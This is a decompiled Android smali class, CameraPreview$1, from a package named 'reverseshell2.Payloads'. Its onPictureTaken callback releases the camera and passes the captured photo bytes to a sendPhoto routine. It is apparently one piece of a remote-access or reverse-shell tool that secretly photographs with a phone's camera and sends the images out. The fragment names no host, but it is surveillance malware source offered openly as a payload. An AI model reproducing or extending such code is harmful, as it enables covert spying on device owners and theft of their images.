.class Lcom/example/reverseshell2/Payloads/CameraPreview$1;
.super Ljava/lang/Object;
.source "CameraPreview.java"

# interfaces
.implements Landroid/hardware/Camera$PictureCallback;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/example/reverseshell2/Payloads/CameraPreview;->startUp(ILjava/io/OutputStream;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/example/reverseshell2/Payloads/CameraPreview;


# direct methods
.method constructor <init>(Lcom/example/reverseshell2/Payloads/CameraPreview;)V
    .locals 0

    .line 56
    iput-object p1, p0, Lcom/example/reverseshell2/Payloads/CameraPreview$1;->this$0:Lcom/example/reverseshell2/Payloads/CameraPreview;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public onPictureTaken([BLandroid/hardware/Camera;)V
    .locals 0

    .line 59
    iget-object p2, p0, Lcom/example/reverseshell2/Payloads/CameraPreview$1;->this$0:Lcom/example/reverseshell2/Payloads/CameraPreview;

    invoke-static {p2}, Lcom/example/reverseshell2/Payloads/CameraPreview;->-$$Nest$mreleaseCamera(Lcom/example/reverseshell2/Payloads/CameraPreview;)V

    .line 60
    iget-object p2, p0, Lcom/example/reverseshell2/Payloads/CameraPreview$1;->this$0:Lcom/example/reverseshell2/Payloads/CameraPreview;

    invoke-static {p2, p1}, Lcom/example/reverseshell2/Payloads/CameraPreview;->-$$Nest$msendPhoto(Lcom/example/reverseshell2/Payloads/CameraPreview;[B)V

    return-void
.end method
